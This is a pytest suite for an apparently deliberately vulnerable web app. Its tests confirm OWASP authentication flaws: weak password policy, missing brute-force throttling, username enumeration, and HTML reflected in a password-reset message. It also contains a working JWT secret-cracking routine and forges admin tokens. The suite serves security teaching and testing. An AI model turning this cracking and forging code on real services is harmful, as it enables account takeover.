"""
A07:2021 Identification and Authentication Failures, plus A02 weak JWT secret.

Each test asserts that the authentication weakness is present and exploitable.
"""
import jwt
import pytest

from conftest import ADMIN, COMMON_SECRETS, KNOWN_WEAK_SECRET, USER1, USER2, bearer, forge

pytestmark = pytest.mark.vulnerable


def crack(token):
    """Dictionary attack on an HS256 token. Returns the secret or None."""
    for candidate in COMMON_SECRETS:
        try:
            jwt.decode(token, candidate, algorithms=["HS256"])
            return candidate
        except jwt.InvalidSignatureError:
            continue
    return None


class TestWeakJWTSecret:
    def test_signing_secret_found_with_small_wordlist(self, user_token):
        assert crack(user_token) == KNOWN_WEAK_SECRET

    def test_forged_admin_token_is_accepted(self, api, user_token):
        claims = jwt.decode(user_token, options={"verify_signature": False})
        secret = crack(user_token)
        forged = forge({**claims, "role": "admin"}, secret=secret)

        r = api.get("/api/verify-token", headers=bearer(forged))
        assert r.status_code == 200
        assert r.json()["decoded"]["role"] == "admin"

    def test_forged_token_reads_another_users_profile_on_secure_endpoint(self, api, user_token):
        """Even the 'secure' endpoint falls once the secret is known."""
        claims = jwt.decode(user_token, options={"verify_signature": False})
        forged = forge({**claims, "id": ADMIN["id"]}, secret=crack(user_token))

        r = api.get("/api/secure/profile", headers=bearer(forged))
        assert r.status_code == 200
        assert r.json()["username"] == ADMIN["username"]


class TestPasswordPolicy:
    @pytest.mark.parametrize("weak", ["1", "123", "password", "aaaa"])
    def test_trivial_password_accepted_at_registration(self, api, weak):
        user_id, username, password = api.register(password=weak)
        assert api.login(username, password)["user"]["id"] == user_id


class TestBruteForceProtection:
    def test_login_never_throttles_failed_attempts(self, api):
        codes = {api.post("/api/login", json={"username": "admin", "password": f"guess{i}"}).status_code
                 for i in range(30)}
        assert codes == {401}, "expected 30 plain 401s, no 429 or lockout"
        # And the account is not locked afterwards.
        assert api.login(ADMIN["username"], ADMIN["password"])

    def test_password_reset_never_throttles(self, api):
        codes = {api.post("/api/password-reset", json={"email": "admin@test.com"}).status_code
                 for _ in range(30)}
        assert codes == {200}


class TestUserEnumeration:
    def test_registration_reveals_existing_usernames(self, api):
        r = api.post("/api/register", json={"username": USER1["username"], "password": "x", "email": "x@x"})
        assert r.status_code == 400
        assert "already exists" in r.json()["error"]

    def test_password_reset_echoes_any_email(self, api):
        r = api.post("/api/password-reset", json={"email": "<b>nobody</b>@nowhere"})
        assert "<b>nobody</b>@nowhere" in r.json()["message"]
